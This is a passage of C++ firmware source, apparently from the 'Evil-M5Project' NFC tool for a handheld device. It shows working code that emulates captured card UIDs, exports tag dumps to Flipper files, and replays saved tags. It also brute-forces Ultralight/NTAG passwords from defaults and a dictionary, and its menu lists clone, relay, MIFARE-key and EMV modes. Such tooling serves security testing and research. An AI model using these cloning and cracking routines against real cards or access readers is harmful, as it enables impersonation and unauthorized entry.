      board().input->update(); if (board().input->next() == Nav::BACK) break;
    }
    mf_auth_active = false; cmd(NFC_CMD_STOP_ALL);
    mfSectorsOk_ = ok; mfSectorsTot_ = sectors;
  }

  // Emulate a UID in ST25R3916 passive-target mode for 120 s (V1 nfc_emulate_uid
  // ino:51326 + the E-key draw ino:53270-53281). showTypes draws the ATQA/SAK
  // line (Read Tag path); the Saved-Tags path omits it. BACK stops early.
  void emulateUid(Context& ctx, const uint8_t* uid, int uid_len, uint16_t atqa, uint8_t sak, bool showTypes) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
    d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Emulating UID");
    d.setText(color::Green, color::Black, 1.0f);
    String u = "UID: "; char bb[4]; for (int i = 0; i < uid_len; i++) { snprintf(bb, sizeof bb, "%02X ", uid[i]); u += bb; }
    d.text(10, 30, u.c_str());
    d.setText(color::Yellow, color::Black, 1.0f); d.text(10, 55, "Target mode active...");
    if (showTypes) { char l[32]; snprintf(l, sizeof l, "ATQA:%04X SAK:%02X", atqa, sak); d.text(10, 70, l); }
    d.fillRect(0, H - 14, W, 14, 0x0841); d.setText(0x5AEB, 0x0841, 1.0f); d.text(4, H - 12, "BACK=stop"); d.flush();
    // Tear down the live reader/initiator session before flipping to target mode. Menu-launched
    // emulates get this via nfcv_restore_isoa() at the SELECT handler; the Read->FOUND->E path does
    // NOT, so without this the chip stays in reader mode and never arms as a target (read->emulate
    // silently fails). Symmetric with the nfcv_restore_isoa() emul_stop already calls at the end.
    cmd(NFC_CMD_STOP_ALL); nfcv_restore_isoa();
    emul_start(uid, uid_len, atqa, sak);
    unsigned long deadline = millis() + 120000UL;
    while (millis() < deadline) {
      board().input->update();
      if (board().input->next() == Nav::BACK) break;
      uint8_t frame[64]; uint8_t tgt = 0;
      int n = emul_poll(frame, sizeof frame, 50, &tgt);
      if (n > 0) cmd(NFC_CMD_GOTO_SENSE);
      else if (tgt & 0x08) cmd(NFC_CMD_GOTO_SENSE);
    }
    emul_stop(); cmd(NFC_CMD_STOP_ALL); nfcv_restore_isoa();   // back to reader mode
  }

  // F=.nfc(Flipper) export (V1 nfc_export_flipper ino:53286-53303): write the
  // in-memory tag to /evil/nfc/<UIDHEX>.nfc, show the result for 1.5 s, stay.
  void exportFlipperFound(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    cmd(NFC_CMD_STOP_ALL);   // release the field before SD (shared SPI)
    char path[80]; int p = snprintf(path, sizeof path, "/evil/nfc/");
    for (int i = 0; i < card_.uid_len && i < 7; i++) p += snprintf(path + p, sizeof(path) - p, "%02X", card_.uid[i]);
    snprintf(path + p, sizeof(path) - p, ".nfc");
    String s;
    if (isClassic(card_.sak)) {
      const char* sub = card_.sak == 0x18 ? "4K" : card_.sak == 0x09 ? "Mini" : "1K";
      s = flipperNfc(card_, true, (const uint8_t*)mfBlocks_, mfCardSectors_ * 4, 16, sub);
    } else if (card_.sak == 0x00) {
      s = flipperNfc(card_, false, ulBuf_, ulPages_, 4, "NTAG/Ultralight");
    } else {
      s = flipperNfc(card_, false, nullptr, 0, 4, "NTAG/Ultralight");   // UID-only fallback
    }
    bool ok = storage().writeText(path, s);
    d.clear(color::Black);
    d.setText(ok ? color::Green : color::Red, color::Black, 1.0f);
    d.text(10, 45, ok ? "Saved .nfc (Flipper)" : ".nfc export failed");
    if (ok) { d.setText(color::Cyan, color::Black, 1.0f); d.text(10, 62, path); }
    d.flush();
    delay(1500);
    dirty_ = true;   // V1 goto read_analysis_redraw (stay on the analysis screen)
  }

  // Saved Tags browser (V1 mode 2, ino:53313-53543): list up to 20 files in
  // /evil/nfc/, scroll, ENTER opens the 2-page viewer, DEL deletes (with a
  // Yes/No popup), E emulates the saved UID. Blocking, like modeMfkey/modeRelay.
  Tick modeSaved(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    String files[20]; int file_count = 0;
    {
      fs::File dir = storage().open("/evil/nfc", "r", false);
      if (dir) {
        while (fs::File entry = dir.openNextFile()) {
          if (!entry.isDirectory() && file_count < 20)
            files[file_count++] = String("/evil/nfc/") + entry.name();
          entry.close();
        }
        dir.close();
      }
    }
    if (file_count == 0) {
      d.clear(color::Black);
      d.setText(color::Red, color::Black, 1.0f); d.text(10, 55, d.width() < 240 ? "No tags: /evil/nfc" : "No saved tags in /evil/nfc/");
      d.flush(); delay(2000);
      state_ = MENU; dirty_ = true; return Tick::CONTINUE;
    }
    int sel = 0, scroll = 0; bool redraw = true;
    while (true) {
      if (redraw) {
        int visible = (file_count - scroll < 7) ? (file_count - scroll) : 7;
        d.clear(color::Black);
        d.fillRect(0, 0, W, 14, 0x0841);
        d.setText(0xFC00, 0x0841, 1.0f); char hh[32]; snprintf(hh, sizeof hh, "Saved (%d tags)", file_count); d.text(2, 3, hh);
        for (int i = 0; i < visible; i++) {
          int idx = scroll + i; bool s = (idx == sel);
          d.setText(s ? color::Green : 0x03E0, color::Black, 1.0f);   // TFT_GREEN / TFT_DARKGREEN
          String fn = files[idx].substring(files[idx].lastIndexOf('/') + 1);
          if (fn.length() > 30) fn = fn.substring(0, 30);
          String row = (s ? "> " : "  ") + fn;
          d.text(4, 18 + i * 14, row.c_str());
        }
        d.fillRect(0, H - 14, W, 14, 0x0841);
        d.setText(0x5AEB, 0x0841, 1.0f); d.text(4, H - 12, d.width() < 240 ? ";/. ENT=vw DEL=rm BACK" : ";/. ENT=view DEL=rm BACK");
        d.flush(); redraw = false;
      }
      board().input->update();
      Nav n = board().input->next(); char k = board().input->nextChar();
      if (n == Nav::BACK) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
      else if (n == Nav::DOWN) { sel = (sel + 1) % file_count; if (sel >= scroll + 7) scroll = sel - 6; if (sel < scroll) scroll = sel; redraw = true; }
      else if (n == Nav::UP)   { sel = (sel - 1 + file_count) % file_count; if (sel < scroll) scroll = sel; if (sel >= scroll + 7) scroll = sel - 6; redraw = true; }
      else if (k == 'd' || k == 'D' || k == '\b') {
        String fn_del = files[sel].substring(files[sel].lastIndexOf('/') + 1);
        d.clear(color::Black);
        d.setText(color::Red, color::Black, 1.0f);    d.text(10, 40, "Delete this file?");
        d.setText(color::White, color::Black, 1.0f);  d.text(10, 60, fn_del.c_str());
        d.setText(color::Yellow, color::Black, 1.0f); d.text(10, 90, "ENTER=Yes  BACK=No");
        d.flush();
        bool confirmed = false;
        board().input->setConfirmMode(true);   // touch: tap left half = Yes, right half = No
        while (true) {
          board().input->update(); Nav n2 = board().input->next();
          if (n2 == Nav::SELECT || n2 == Nav::LEFT)  { confirmed = true; break; }
          if (n2 == Nav::BACK   || n2 == Nav::RIGHT) break;
          delay(10);
        }
        board().input->setConfirmMode(false);
        if (confirmed) {
          storage().remove(files[sel].c_str());
          for (int i = sel; i < file_count - 1; i++) files[i] = files[i + 1];
          file_count--;
          if (file_count == 0) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
          if (sel >= file_count) sel = file_count - 1;
          if (sel < scroll) scroll = sel;
        }
        redraw = true;
      }
      else if (n == Nav::SELECT) { savedViewer(ctx, files[sel]); redraw = true; }
      delay(10);
    }
  }

  // Two-page saved-tag viewer (V1 ino:53396-53535): page 1 scrollable card info,
  // page 2 (D) scrollable block data, E emulates the UID parsed from the file.
  void savedViewer(Context& ctx, const String& path) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    String info_lines[20]; int info_count = 0;
    String block_lines[80]; int block_count = 0;
    uint8_t emu_uid[10]; int emu_len = 0;
    uint8_t emu_idm[8] = {0}, emu_pmm[8] = {0}; uint16_t emu_sc = 0;
    bool has_felica = false, is_flipper_felica = false;
    FelicaBlock emu_fblks[FELICA_FLIPPER_BLOCKS] = {}; int emu_fnblks = 0;
    // Parse space-separated hex byte pairs, stopping cleanly at any non-hex character.
    auto parseHex = [](const String& s, uint8_t* out, int maxBytes) -> int {
      int pos = 0, cnt = 0, len = (int)s.length();
      while (pos < len && cnt < maxBytes) {
        while (pos < len && (s[pos] == ' ' || s[pos] == '\t')) pos++;
        if (pos + 1 >= len) break;
        int hi = fnfc_hexval(s[pos]);
        int lo = (hi >= 0) ? fnfc_hexval(s[pos + 1]) : -1;
        if (hi < 0 || lo < 0) break;
        out[cnt++] = (uint8_t)((hi << 4) | lo);
        pos += 2;
      }
      return cnt;
    };
    {
      fs::File f = storage().open(path.c_str(), "r", false);
      if (f) {
        while (f.available()) {
          String line = f.readStringUntil('\n'); line.trim();
          if (line.startsWith("Block ") && block_count < 80) block_lines[block_count++] = line;
          else if (line.length() > 0 && line[0] != '#' && info_count < 20) info_lines[info_count++] = line;
          if (line.startsWith("Device type:")) {
            String dt = line.substring(12); dt.trim();
            if (dt.equalsIgnoreCase("FeliCa")) is_flipper_felica = true;
          } else if (line.startsWith("UID:") && emu_len == 0) {
            emu_len = parseHex(line.substring(4), emu_uid, 10);
          } else if (line.startsWith("IDm:") && !has_felica) {
            if (parseHex(line.substring(4), emu_idm, 8) == 8) has_felica = true;
          } else if (line.startsWith("Manufacture id:") && !has_felica) {
            if (parseHex(line.substring(15), emu_idm, 8) == 8) { has_felica = true; is_flipper_felica = true; }
          } else if (line.startsWith("PMm:")) {
            parseHex(line.substring(4), emu_pmm, 8);
          } else if (line.startsWith("Manufacture parameter:")) {
            parseHex(line.substring(22), emu_pmm, 8);
          } else if (line.startsWith("System Code:")) {
            String us = line.substring(12); us.trim();
            if (us.length() > 0 && !us.equalsIgnoreCase("none")) emu_sc = (uint16_t)strtol(us.c_str(), NULL, 16);
          } else if (is_flipper_felica && emu_sc == 0 && line.startsWith("System 00:")) {
            String us = line.substring(10); us.trim();
            if (us.length() >= 4) emu_sc = (uint16_t)strtol(us.substring(0, 4).c_str(), NULL, 16);
          } else if (has_felica && line.startsWith("Block ") && emu_fnblks < FELICA_FLIPPER_BLOCKS) {
            int colon = line.indexOf(':');
            if (colon > 6) {
              String idxStr = line.substring(6, colon);
              String ds = line.substring(colon + 1); ds.trim();
              if (is_flipper_felica) {
                // Flipper FeliCa Lite .nfc: decimal slot index 0..27 with 18 bytes (SF1 SF2 + 16 data bytes).
                bool allDigits = idxStr.length() > 0;
                for (int i = 0; i < (int)idxStr.length(); i++) {
                  if (idxStr[i] < '0' || idxStr[i] > '9') { allDigits = false; break; }
                }
                if (allDigits) {
                  int idx = idxStr.toInt();
                  uint8_t raw[18] = {0};
                  int cnt = parseHex(ds, raw, 18);
                  if (idx >= 0 && idx < FELICA_FLIPPER_BLOCKS && cnt == 18 && raw[0] == 0x00 && raw[1] == 0x00) {
                    uint8_t addr = FELICA_FLIPPER_ADDRS[idx];
                    emu_fblks[emu_fnblks].addr = addr;
                    emu_fblks[emu_fnblks].valid = true;
                    memcpy(emu_fblks[emu_fnblks].data, raw + 2, 16);
                    emu_fnblks++;
                    if (addr == 0x85 && emu_sc == 0) {
                      emu_sc = (uint16_t)(((uint16_t)raw[2] << 8) | raw[3]);
                    }
                  }
                }
              } else {
                // Evil-M5Project .txt format: hex block address with 16 data bytes.
                uint8_t addr = (uint8_t)strtol(idxStr.c_str(), NULL, 16);
                uint8_t data[16] = {0};
                if (parseHex(ds, data, 16) == 16) {
                  emu_fblks[emu_fnblks].addr = addr;
                  emu_fblks[emu_fnblks].valid = true;
                  memcpy(emu_fblks[emu_fnblks].data, data, 16);
                  emu_fnblks++;
                }
              }
            }
          }
        }
        f.close();
      }
    }
    if (is_flipper_felica && !has_felica && emu_len == 8) { memcpy(emu_idm, emu_uid, 8); has_felica = true; }
    String fn = path.substring(path.lastIndexOf('/') + 1);
    String hdr = fn.length() > 30 ? fn.substring(0, 30) : fn;
    bool show_blocks = false; int blk_scroll = 0, info_scroll = 0;
    const int info_visible = 8; bool redraw = true;
    while (true) {
      if (redraw) {
        d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
        d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, hdr.c_str());
        if (!show_blocks) {
          d.setText(color::Green, color::Black, 1.0f);
          int vis = (info_visible < info_count - info_scroll) ? info_visible : (info_count - info_scroll);
          for (int i = 0; i < vis; i++) d.text(4, 18 + i * 13, info_lines[info_scroll + i].substring(0, 38).c_str());
          d.fillRect(0, H - 14, W, 14, 0x0841); d.setText(0x5AEB, 0x0841, 1.0f);
          char fb[48];
          if (info_count > info_visible) snprintf(fb, sizeof fb, ";/.=pg E=Emu %s BACK", block_count > 0 ? "D=Data" : "");
          else if (block_count > 0)      snprintf(fb, sizeof fb, "E=Emu D=Data(%d) BACK=list", block_count);
          else                           snprintf(fb, sizeof fb, "E=Emulate  BACK=list");
          d.text(4, H - 12, fb);
        } else {
          d.setText(color::Cyan, color::Black, 1.0f);
          int vis = (8 < block_count - blk_scroll) ? 8 : (block_count - blk_scroll);
          for (int i = 0; i < vis; i++) d.text(2, 18 + i * 13, block_lines[blk_scroll + i].substring(0, 39).c_str());
          d.fillRect(0, H - 14, W, 14, 0x0841); d.setText(0x5AEB, 0x0841, 1.0f);
          char fb[48]; snprintf(fb, sizeof fb, ";/.=scroll %d/%d BACK=info", blk_scroll / 8 + 1, (block_count + 7) / 8);
          d.text(4, H - 12, fb);
        }
        d.flush(); redraw = false;
      }
      board().input->update();
      Nav n = board().input->next(); char k = board().input->nextChar();
      if (n == Nav::BACK) { if (show_blocks) { show_blocks = false; redraw = true; continue; } else return; }
      if (!show_blocks && (k == 'd' || k == 'D') && block_count > 0) { show_blocks = true; blk_scroll = 0; redraw = true; continue; }
      if (!show_blocks && info_count > info_visible && n == Nav::DOWN) {
        int mx = (info_count - info_visible > 0) ? (info_count - info_visible) : 0;
        info_scroll += info_visible; if (info_scroll > mx) info_scroll = mx; redraw = true; continue;
      }
      if (!show_blocks && info_count > info_visible && n == Nav::UP) { info_scroll -= info_visible; if (info_scroll < 0) info_scroll = 0; redraw = true; continue; }
      if (show_blocks && n == Nav::DOWN) { int mx = (block_count - 8 > 0) ? (block_count - 8) : 0; blk_scroll += 8; if (blk_scroll > mx) blk_scroll = mx; redraw = true; continue; }
      if (show_blocks && n == Nav::UP)   { blk_scroll -= 8; if (blk_scroll < 0) blk_scroll = 0; redraw = true; continue; }
      if (!show_blocks && (k == 'e' || k == 'E' || n == Nav::SELECT)) {   // SELECT = Nav alias for 'E' (emulate) on keyboard-less devices
        if (has_felica) {
          emulateFelica(ctx, emu_idm, emu_pmm, emu_sc ? emu_sc : 0x88B4, emu_fblks, emu_fnblks, emu_fnblks);
        } else if (emu_len > 0) {
          emulateUid(ctx, emu_uid, emu_len, 0x0004, 0x08, false);   // V1 emu_atqa/emu_sak
        }
        return;
      }
      delay(10);
    }
  }

  // Ultralight / NTAG (V1 mode 8 ino:54899): "dump + counter + signature + pwd BF".
  // GET_VERSION identifies the exact model, then every page is dumped (tracking the
  // first locked page), the NTAG21x tamper counter (READ_CNT) and 32-byte ECC
  // originality signature (GET_SIG) are read, and a scrollable hex viewer offers
  // S=save (.txt incl. counter+signature) and P=PWD_AUTH brute-force (FFFFFFFF /
  // 00000000 + /evil/nfc/ul_pwd.txt dictionary). Blocking, like modeSaved.
  Tick modeUl(Context& ctx) {
    using namespace nfc_hat;
    (void)ctx;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    if (!ulBuf_) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
    d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "UL / NTAG");
    d.setText(color::Yellow, color::Black, 1.0f); d.text(20, 55, "Place tag on reader...");
    d.fillRect(0, H - 14, W, 14, 0x0841); d.setText(0x5AEB, 0x0841, 1.0f); d.text(4, H - 12, "BACK=menu"); d.flush();
    CardInfo card = {};
    while (!card.valid) {
      board().input->update();
      if (board().input->next() == Nav::BACK) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
      card = activate(); if (!card.valid) delay(180);
    }
    uint8_t ver[8]; int vlen = ul_get_version(ver);
    UlType ut = (vlen >= 7) ? ul_identify(ver, vlen) : ul_identify_legacy();
    if (ut.total > 231) ut.total = 231;
    memset(ulBuf_, 0, 231 * 4);
    int read_ok = 0, first_locked = -1;
    for (int p = 0; p < ut.total; p += 4) {
      uint8_t buf[16];
      if (ul_read16((uint8_t)p, buf)) { int n = ut.total - p; if (n > 4) n = 4; memcpy(&ulBuf_[p * 4], buf, n * 4); read_ok += n; }
      else if (first_locked < 0) first_locked = p;
      delay(2);
    }
    card = activate();
    uint8_t cnt3[3]; int has_cnt = ut.has_version ? ul_read_cnt(0, cnt3) : 0;
    if (!card.valid) card = activate();
    uint8_t sig32[32]; int has_sig = ut.has_version ? ul_get_sig(sig32) : 0;

    // Decode the NDEF (URL / Text / Smart-Poster) like the Read Tag path does, so the Ultralight/NTAG
    // screen shows the payload IN CLEAR, not just a hex page dump. Same decoder analyzeTag() uses.
    char ulNdef[128] = {0};
    int  ulNdefKind = (read_ok >= 16) ? parse_ndef(ulBuf_, ut.total, ulNdef, sizeof ulNdef) : 0;

    int page_view = 0; bool need_draw = true;
    while (true) {
      if (need_draw) {
        d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
        d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, ut.name);
        d.setText(color::Green, color::Black, 1.0f);
        String uid = "UID:"; char bb[4]; for (int i = 0; i < card.uid_len && i < 7; i++) { snprintf(bb, sizeof bb, " %02X", card.uid[i]); uid += bb; }
        d.text(2, 17, uid.c_str());
        char l[48]; d.setText(color::Cyan, color::Black, 1.0f);
        int q = snprintf(l, sizeof l, "Pg %d/%d rd=%d", ut.total, ut.total, read_ok);
        if (has_cnt) snprintf(l + q, sizeof(l) - q, " cnt=%02X%02X%02X", cnt3[2], cnt3[1], cnt3[0]);
        d.text(2, 29, l);
        d.setText(has_sig ? color::Green : color::DarkGray, color::Black, 1.0f);
        snprintf(l, sizeof l, "Sig:%s", has_sig ? "yes" : "no"); d.text(2, 41, l);
        d.setText(first_locked >= 0 ? 0xFC00 : color::DarkGray, color::Black, 1.0f);
        if (first_locked >= 0) { snprintf(l, sizeof l, "locked@p%d", first_locked); d.text(70, 41, l); }
        else d.text(70, 41, "all readable");
        int y = 54;
        if (ulNdefKind > 0) {   // decoded payload in clear, above the hex dump
          d.setText(color::Yellow, color::Black, 1.0f);
          d.text(2, y, ulNdefKind == 1 ? "URL:" : "Txt:"); y += 11;
          d.setText(color::Green, color::Black, 1.0f);
          d.text(2, y, String(ulNdef).substring(0, 26).c_str()); y += 11;
        }
        d.setText(color::White, color::Black, 1.0f);
        for (int i = 0; i < 4 && (page_view + i) < ut.total; i++) {
          int pg = page_view + i; char hx[40]; int r = snprintf(hx, sizeof hx, "p%02X:", pg);
          for (int j = 0; j < 4; j++) r += snprintf(hx + r, sizeof(hx) - r, " %02X", ulBuf_[pg * 4 + j]);
          d.text(2, y, hx); y += 11;
        }
        d.fillRect(0, H - 14, W, 14, 0x0841); d.setText(0x5AEB, 0x0841, 1.0f); d.text(2, H - 12, d.width() < 240 ? "S=sv P=pwd ;/.pg BACK" : "S=save P=pwd ;/.pg BACK");
        d.flush(); need_draw = false;
      }
      board().input->update();
      Nav n = board().input->next(); char k = board().input->nextChar();
      if (n == Nav::BACK) { cmd(NFC_CMD_STOP_ALL); state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
      if (n == Nav::DOWN) { if (page_view + 4 < ut.total) { page_view += 4; need_draw = true; } }
      if (n == Nav::UP)   { if (page_view - 4 >= 0)         { page_view -= 4; need_draw = true; } }
      if (k == 's' || k == 'S' || n == Nav::SELECT) {   // SELECT = Nav alias for 'S' (save) on keyboard-less devices
        cmd(NFC_CMD_STOP_ALL);   // release the field before SD (shared SPI)
        char fn[72]; snprintf(fn, sizeof fn, "/evil/nfc/ul_%02X%02X%02X%02X.txt", card.uid[0], card.uid[1], card.uid[2], card.uid[3]);
        String out = "UID:"; char h[8]; for (int i = 0; i < card.uid_len; i++) { snprintf(h, sizeof h, " %02X", card.uid[i]); out += h; } out += "\n";
        char hb[48]; snprintf(hb, sizeof hb, "ATQA: %04X\n", card.atqa); out += hb;
        snprintf(hb, sizeof hb, "SAK: %02X\n", card.sak); out += hb;
        out += "Type: "; out += ut.name; out += "\n";
        snprintf(hb, sizeof hb, "Pages: %d\n", ut.total); out += hb;
        if (has_cnt) { snprintf(hb, sizeof hb, "Counter: %02X%02X%02X\n", cnt3[2], cnt3[1], cnt3[0]); out += hb; }
        if (has_sig) { out += "Signature:"; for (int i = 0; i < 32; i++) { snprintf(hb, sizeof hb, " %02X", sig32[i]); out += hb; } out += "\n"; }
        for (int pg = 0; pg < ut.total; pg++) { char line[48]; int r = snprintf(line, sizeof line, "Page %d:", pg);
          for (int j = 0; j < 4; j++) r += snprintf(line + r, sizeof(line) - r, " %02X", ulBuf_[pg * 4 + j]); out += line; out += "\n"; }
        bool ok = storage().writeText(fn, out.c_str());
        d.fillRect(0, H - 26, W, 12, color::Black); d.setText(ok ? color::Green : color::Red, color::Black, 1.0f);
        d.text(2, H - 25, ok ? fn : "SD save failed"); d.flush();
        delay(1200); need_draw = true;
      }
      if ((k == 'p' || k == 'P') && ut.has_pwd) {
        uint8_t found[4] = {0}, pack[2] = {0}; bool hit = false; long tried = 0; bool cancel = false;
        uint8_t defs[2][4] = { {0xFF,0xFF,0xFF,0xFF}, {0x00,0x00,0x00,0x00} };
        for (int di = 0; di < 2 && !hit; di++) { activate(); tried++; if (ul_pwd_auth(defs[di], pack)) { memcpy(found, defs[di], 4); hit = true; } }
        if (!hit) {
          fs::File pf = storage().open("/evil/nfc/ul_pwd.txt", "r", false);
          if (pf) {
            while (pf.available() && !hit && !cancel) {
              String ln = pf.readStringUntil('\n'); ln.trim(); uint8_t pw[4];
              if (!ul_parse_pwd_line(ln.c_str(), pw)) continue;
              activate(); tried++;
              if (ul_pwd_auth(pw, pack)) { memcpy(found, pw, 4); hit = true; break; }
              if ((tried & 0x0F) == 0) {
                d.fillRect(0, 41, W, 12, color::Black); d.setText(color::Yellow, color::Black, 1.0f);
                char l[32]; snprintf(l, sizeof l, "PWD BF... tried %ld", tried); d.text(2, 41, l); d.flush();
                board().input->update(); if (board().input->next() == Nav::BACK) cancel = true;
              }
            }
            pf.close();
          }
        }
        d.fillRect(0, 41, W, 12, color::Black);
        char l[48];
        if (hit) { d.setText(color::Green, color::Black, 1.0f);
          snprintf(l, sizeof l, "PWD %02X%02X%02X%02X PACK %02X%02X", found[0], found[1], found[2], found[3], pack[0], pack[1]); d.text(2, 41, l); }
        else { d.setText(cancel ? 0xFC00 : color::Red, color::Black, 1.0f);
          snprintf(l, sizeof l, cancel ? "PWD BF cancelled (%ld)" : "PWD not found (%ld)", tried); d.text(2, 41, l); }
        d.flush(); delay(1600); activate(); need_draw = true;
      }
      delay(10);
    }
  }

  void exit(Context& ctx) override {
    (void)ctx; board().input->setTextMode(false); nfc_hat::close();
    if (mfBlocks_) { free(mfBlocks_); mfBlocks_ = nullptr; }
    if (ulBuf_)    { free(ulBuf_);    ulBuf_ = nullptr; }
  }

 private:
  enum State { NOHAT, MENU, READ, FOUND, FOUND_FELICA, DEFER, MIFARE, UL, VFB, ST25, AMIIBO, RELAY,
               WUID, WCLONE, WNDEF, MFKEY, EMV, DESFIRE, CALYPSO, SAVED };
  static constexpr int kItems = 14;
  // Screen dims. Default to the Cardputer 240x135 and are set live from the display in
  // enter() so every W/H-anchored bar, footer and right edge fits any panel (Core2 320x240,
  // ...). On the Cardputer W==d.width()==240 and H==d.height()==135, so rendering is identical.
  int W = 240, H = 135;
  ScaledDisplay view_;   // for the screens below laid out in fixed Cardputer pixels
  static constexpr const char* kLabels[kItems] = {
    "Read Tag", "Saved Tags", "EMV Reader", "Write NDEF", "Write Clone", "Write UID",
    "Relay/Emul", "Ultralight/NTAG", "ISO-V/F/B Scan", "DESFire", "mfkey (MIFARE)",
    "Amiibo", "Calypso (ISO-B)", "ST25TB" };

  void drawMenu(Context& ctx) {
    Display& d = ctx.display;
    d.setText(0xFC00, theme().taskbarBg, lay::title(d));  // size-1.5 row font (also the header title)
    const int lineH = d.fontHeight() + lay::px(d, 4);     // V1 16px at size 1.5 (fontHeight 12 + 4)
    const int listY = lay::px(d, 18), maxVis = (H - listY - lay::px(d, 14)) / lineH;
    if (sel_ < start_) start_ = sel_;
    if (sel_ >= start_ + maxVis) start_ = sel_ - maxVis + 1;
    d.clear(theme().menuBg);
    d.fillRect(0, 0, W, lay::px(d, 16), theme().taskbarBg);
    d.drawFastHLine(0, lay::px(d, 16), W, 0xFC00);
    d.text(W / 2 - lay::px(d, 40), lay::px(d, 2), "Cap NFC");
    for (int i = 0; i < maxVis && (start_ + i) < kItems; i++) {
      int idx = start_ + i, y = listY + i * lineH;
      if (idx == sel_) { d.fillRect(0, y, W, lineH, theme().menuSelBg); d.setText(theme().menuTextFocus, theme().menuSelBg, lay::title(d)); }
      else             { d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d)); }
      d.text(lay::px(d, 10), y + lay::px(d, 2), kLabels[idx]);
    }
    d.fillRect(0, H - lay::px(d, 14), W, lay::px(d, 14), theme().taskbarBg);
    d.setText(0x5AEB, theme().taskbarBg, lay::body(d)); d.text(lay::px(d, 4), H - lay::px(d, 12), ";/. ENT BACK");
    d.flush();
  }

  void drawScan(Context& ctx) {
    Display& d = ctx.display;
    d.clear(color::Black);
    d.fillRect(0, 0, W, lay::px(d, 14), 0x0841);
    d.setText(0xFC00, 0x0841, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 3), "Cap NFC Read");
    d.setText(color::Yellow, color::Black, lay::body(d)); d.text(lay::px(d, 30), lay::px(d, 55), "Place tag on reader...");
    d.fillRect(0, H - lay::px(d, 14), W, lay::px(d, 14), 0x0841);
    d.setText(0x5AEB, 0x0841, lay::body(d)); d.text(lay::px(d, 4), H - lay::px(d, 12), "BACK=menu");
    d.flush();
  }

  // Read Tag analysis screen, byte-faithful to V1 (ino:53170-53209): UID/ATQA/
  // SAK/Type, plus the auto-read result line (MIFARE "Sectors: x/y read" or the
  // decoded NDEF URL/Text) and the ENTER/F/E/BACK key legend at V1's y_opt.
  void drawFound(Context& ctx) {
    using namespace nfc_hat;
    Display& d = ctx.display;
    bool cls = isClassic(card_.sak);
    d.clear(color::Black);
    d.fillRect(0, 0, W, lay::px(d, 14), 0x0841);
    d.setText(0xFC00, 0x0841, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 3), "Tag Found!");
    char l[48];
    d.setText(color::Green, color::Black, lay::body(d));
    String uid = "UID: "; char b[4];
    for (int i = 0; i < card_.uid_len; i++) { snprintf(b, sizeof b, "%02X ", card_.uid[i]); uid += b; }
    d.text(lay::px(d, 10), lay::px(d, 20), uid.c_str());
    snprintf(l, sizeof l, "ATQA: %04X  SAK: %02X", card_.atqa, card_.sak); d.text(lay::px(d, 10), lay::px(d, 34), l);
    // NTAG/Ultralight: show the exact variant (NTAG215, UL EV1 MF0UL11, ...) from GET_VERSION;
    // fall back to the generic SAK-based name for every other technology.
    snprintf(l, sizeof l, "Type: %s", (card_.sak == 0x00 && ulTypeName_) ? ulTypeName_ : typeName(card_));
    d.text(lay::px(d, 10), lay::px(d, 48), l);
    if (cls) {   // MIFARE read-all result
      d.setText(mfSectorsOk_ > 0 ? color::Green : color::Red, color::Black, lay::body(d));
      snprintf(l, sizeof l, "Sectors: %d/%d read", mfSectorsOk_, mfCardSectors_); d.text(lay::px(d, 10), lay::px(d, 62), l);
    }
    if (ulNdefKind_ > 0) {   // decoded NDEF (URL / Text), word-wrapped on 2 lines
      d.setText(color::Yellow, color::Black, lay::body(d)); d.text(lay::px(d, 10), lay::px(d, 62), ulNdefKind_ == 1 ? "URL:" : "Text:");
      d.setText(color::Green, color::Black, lay::body(d));
      String nc(ulNdef_);
      d.text(lay::px(d, 10), lay::px(d, 74), nc.substring(0, 36).c_str());
      if (nc.length() > 36) d.text(lay::px(d, 10), lay::px(d, 86), nc.substring(36, 72).c_str());
    }
    d.setText(color::Cyan, color::Black, lay::body(d));
    int y_opt = (cls || ulNdefKind_ > 0) ? lay::px(d, 98) : lay::px(d, 70);
    d.text(lay::px(d, 10), y_opt, "ENTER=Save  F=.nfc(Flipper)");
    d.text(lay::px(d, 10), y_opt + lay::px(d, 12), "E = Emulate  BACK = Rescan");
    d.fillRect(0, H - lay::px(d, 14), W, lay::px(d, 14), 0x0841);
    d.setText(0x5AEB, 0x0841, lay::body(d));
    snprintf(l, sizeof l, "UID len: %d bytes", card_.uid_len); d.text(lay::px(d, 4), H - lay::px(d, 12), l);
    d.flush();
  }

  void drawFoundFelica(Context& ctx) {
    using namespace nfc_hat;
    Display& d = ctx.display;
    d.clear(color::Black);
    d.fillRect(0, 0, W, lay::px(d, 14), 0x0841);
    d.setText(0xFC00, 0x0841, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 3), "FeliCa Tag Found!");
    char l[48];
    d.setText(color::Green, color::Black, lay::body(d));
    snprintf(l, sizeof l, "IDm: %02X%02X%02X%02X%02X%02X%02X%02X",
             felicaIdm_[0], felicaIdm_[1], felicaIdm_[2], felicaIdm_[3],
             felicaIdm_[4], felicaIdm_[5], felicaIdm_[6], felicaIdm_[7]);
    d.text(lay::px(d, 10), lay::px(d, 20), l);
